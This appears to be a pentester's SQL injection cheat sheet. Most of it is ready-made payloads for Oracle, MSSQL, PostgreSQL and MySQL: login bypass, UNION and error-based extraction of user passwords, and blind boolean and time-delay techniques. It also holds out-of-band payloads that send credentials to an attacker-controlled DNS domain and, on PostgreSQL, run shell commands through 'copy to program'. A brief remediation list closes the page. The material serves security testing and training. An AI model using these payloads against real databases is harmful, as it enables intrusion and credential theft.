# SQL Injections

--8<-- "components/legal-disclaimers.md:active"

Cheat sheet reference: https://portswigger.net/web-security/sql-injection/cheat-sheet

## Core Concept

Hijack a SQL query by breaking out of the intended input context (e.g. `'` for strings):

```sql
-- Intended query
select * from ma_table where col = '$var' and ...;

-- Injected ($var = ' or 1=1;--)
select * from ma_table where col = '' or 1=1;--' and ...;
```

- **Logic**: `or 1=1` (always **true**), `and 1=2` (always **false**), `or 1=2` (**neutral**)
- **Wildcard**: `like 'marc%'`

---

## Quick Syntax Reference

!!! tip "Comments & MySQL Casting"
    - Always use `-- ` **with** a trailing space.
    - MySQL casting: use `char` for strings and `signed`/`unsigned` for integers.

| Operation | Oracle | MSSQL | PgSQL | MySQL |
| :--- | :--- | :--- | :--- | :--- |
| **Comment** | `--comm` | `--comm`<br>`/*comm*/` | `--comm`<br>`/*comm*/` | `#comm`<br>`-- comm` (space)<br>`/*comm*/` |
| **Concatenation** | `'a' \|\| 'b'` | `'a' + 'b'` | `'a' \|\| 'b'` | `'a' 'b'` (space)<br>`concat('a', 'b')` |
| **Substring** (`s`: start, `l`: len) | `substr('abc', s, l)` | `substring('abc', s, l)`<br>`left(x, l)` / `right(x, l)` | `substring('abc', s, l)`<br>`left(x, l)` / `right(x, l)` | `substring('abc', s, l)`<br>`mid(x, s, l)`<br>`left(x, l)` / `right(x, l)` |
| **ASCII** | `ascii(x)` | `ascii(x)` | `ascii(x)` | `ascii(x)`<br>`ord(x)` |
| **Length** | `length(x)` | `len(x)` | `length(x)`<br>`char_length(x)` | `length(x)`<br>`char_length(x)` |
| **Batched queries** | `/` | `QA; QB`<br>`QA QB` | `QA; QB` | `QA; QB` |

### Data Types & Casting

| Type | Oracle | MSSQL | PgSQL | MySQL |
| :--- | :--- | :--- | :--- | :--- |
| **String** (`s` = size) | `varchar2(s)` | `varchar(s)` | `varchar(s)`<br>`text` | `varchar(s)`<br>`char(s)` |
| **Int** | `number`<br>`integer` | `int`<br>`bigint` | `int`<br>`integer` | `int` |
| **Float** (`t` = total, `v` = dec.) | `number(t, v)` | `decimal(t, v)`<br>`float` | `numeric(t, v)`<br>`float` | `decimal(t, v)`<br>`float` |
| **Date** | `date`<br>`timestamp` | `date`<br>`datetime` | `date`<br>`timestamp` | `date`<br>`datetime` |
| **Boolean** | None | `bit` | `boolean` | `boolean`<br>`tinyint(1)` |
| **Cast** | `to_char(x)`<br>`to_number(x)`<br>`to_date(x, format)` | `cast(x as TYPE)`<br>`convert(TYPE, x)` | `cast(x as TYPE)`<br>`x::TYPE` | `cast(x as TYPE)`<br>`str_to_date(x)` |

### Entry Points

```sql
-- SELECT
select * from t join $var on ($var = $var2) where col = $var group by $var having fct($var) order by $var asc/desc limit $var

-- INSERT / UPDATE / DELETE
insert into t (col, col2) values ($var, $var2), ($var3, $var4);
update t set col = $var, col2 = $var2 where col = $var3;
delete from t where col = $var;

-- STACKED QUERIES (except Oracle)
select * from products where category = ''; select * from users--'
```

---

## Reconnaissance & Schema Enumeration

### Column Count & Types

```sql
-- Count columns via ORDER BY (increment x until error)
' order by 1--

-- Count columns via UNION (add nulls until no error; Oracle needs FROM DUAL)
' union select null, null--
' union select null, null from dual--

-- Probe column data types one by one (avoid implicit casts)
' union select 'stringtest', null--
' union select null, 'stringtest'--
```

### Metadata (Version, Tables, Columns)

```sql
' union select @@version, null--
```

| Metadata | Oracle | MSSQL / PgSQL / MySQL |
| :--- | :--- | :--- |
| **Version** | `select banner from v$version`<br>`select version from v$instance` | **MSSQL/MySQL:** `select @@version`<br>**PgSQL:** `select version()` |
| **Tables** | `select owner, table_name, tablespace_name from all_tables` | `select table_catalog, table_schema, table_name, table_type from information_schema.tables` |
| **Columns** | `select owner, table_name, column_name, data_type from all_tab_columns` | `select table_catalog, table_schema, table_name, column_name, data_type from information_schema.columns` |

- **Oracle notes**: `owner` (owner user), `tablespace_name` (physical storage), `table_name` / `column_name` (uppercase).
- **Others notes**: `table_catalog` (DB name), `table_schema` (namespace), `table_type` (base table or view).

---

## Data Manipulation & Exfiltration

### Quick Payloads

```sql
-- Bypass condition (same table)
cat'--
' or 1=1--

-- UNION from another table (match column count & types)
' union select col1, col2 from t--

-- Compact multiple columns into a single varchar
' union select cast(col1 as varchar) || ' ~ ' || cast(col2 as varchar), null from t--

-- Alter data via UPDATE
value', rank = 'admin
```

### Error-Based Leakage

Trigger an error that leaks the queried value :

```sql
' union select 'foo' where 1 = (select password from users where username = 'admin' limit 1), null--
```

| Oracle | MSSQL | PgSQL | MySQL |
| :--- | :--- | :--- | :--- |
| `/` | `select 'foo' where 1 = (select ... limit 1)` | `select cast((select ... limit 1) as int)` | `select 'foo' where 1=1 and extractvalue(1, concat(0x5c, (select ... limit 1)))` |

### Out-of-Band (DNS Exfiltration)

Requires an attacker-controlled DNS server logging `*.domain.com` :

```sql
-- Oracle example (test, then exfiltrate via subdomain)
' union select extractvalue(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://' || (select username || '~' || password from users) || '.domain.com"> %remote;]>'), '/1') from dual--
```

| Operation | Oracle | MSSQL | PgSQL | MySQL (Windows only) |
| :--- | :--- | :--- | :--- | :--- |
| **DNS Test** | `select extract(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "{URL}"> %remote;]>'), '/1') from dual` | `select utl_inaddr.get_host_address('{URL}')`<br>`exec master..xp_dirtree '{URL}/a'` | `copy (SELECT '') to program 'nslookup {URL}'` | `load_file('\\\\{URL}\a')`<br>`select ... into outfile '\\\\{URL}\a'` |
| **Exfiltrate** | `select extract(xmltype('<?xml version="1.0" encoding="UTF-8"><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://' \|\| (select {secret} from ...) \|\| '{DOMAIN}"> %remote;]>'), '/1') from dual` | `declare @p varchar(1024); set @p=(select {secret} from ...); exec('master..xp_dirtree "//' + @p + '{DOMAIN}/a"')` | `create or replace function f() return void as $$ declare c text; declare p text; begin select into p (select {secret} from ...); c:= 'copy (select '''') to program ''nslookup ' \|\| p \|\| '{DOMAIN}'''; execute c; end; $$ language plpgsql security definer; select f();` | `select {secret} into outfile '\\\\{DOMAIN}\a' from ...` |

---

## Blind Injection Techniques

Use single-cell queries to infer data one character at a time.

### Boolean-Based (Logic)

Compare characters using `substring` / `substr` (note: `<` and `>` follow ASCII order, so digits are `< 'm'`) :

```sql
' and (select substring(password, 1, 1) from users where username = 'admin') = 'a'--
' and (select substring(password, 1, 1) from users where username = 'admin') >= 'm'--
```

### Conditional Error

```sql
' and (select case when (cond) then 1/0 else null end)--
```

| Oracle | MSSQL | PgSQL | MySQL |
| :--- | :--- | :--- | :--- |
| `select case when (cond) then to_char(1/0) else null end from dual` | `select case when (cond) then 1/0 else null end` | `1 = (select case when (cond) then 1/(select 0) else null end)` | `select if (cond, (select table_name from information_schema.tables), 'a')` |

### Conditional Delay

```sql
' and (select case when (cond) then pg_sleep(5) else pg_sleep(0) end) is not null--
```

| Operation | Oracle | MSSQL | PgSQL | MySQL |
| :--- | :--- | :--- | :--- | :--- |
| **Delay** | `dbms_pipe.receive_message('a', x)` | `waitfor delay '0:0:x'` | `pg_sleep(x)` | `sleep(x)` |
| **Conditional** | `1=(select case when (cond) then 'a' \|\| dbms_pipe.receive_message('a', 5) else null end from dual)` | `1=(select case when (cond) then (select 1 where 1=1 waitfor delay '0:0:5') else 1 end)` | `(select case when (cond) then pg_sleep(x) else pg_sleep(0) end) is not null` | `1=(select case when (cond) then sleep(5) else 0 end)` |

---

## Remediation

- Use an **ORM** (e.g., Laravel Eloquent) or parameterized/prepared queries for **every** query.
- Apply the **principle of least privilege** to the DB user/role and process.
- Disable unnecessary DBMS features (shell execution, outbound DNS/HTTP requests).
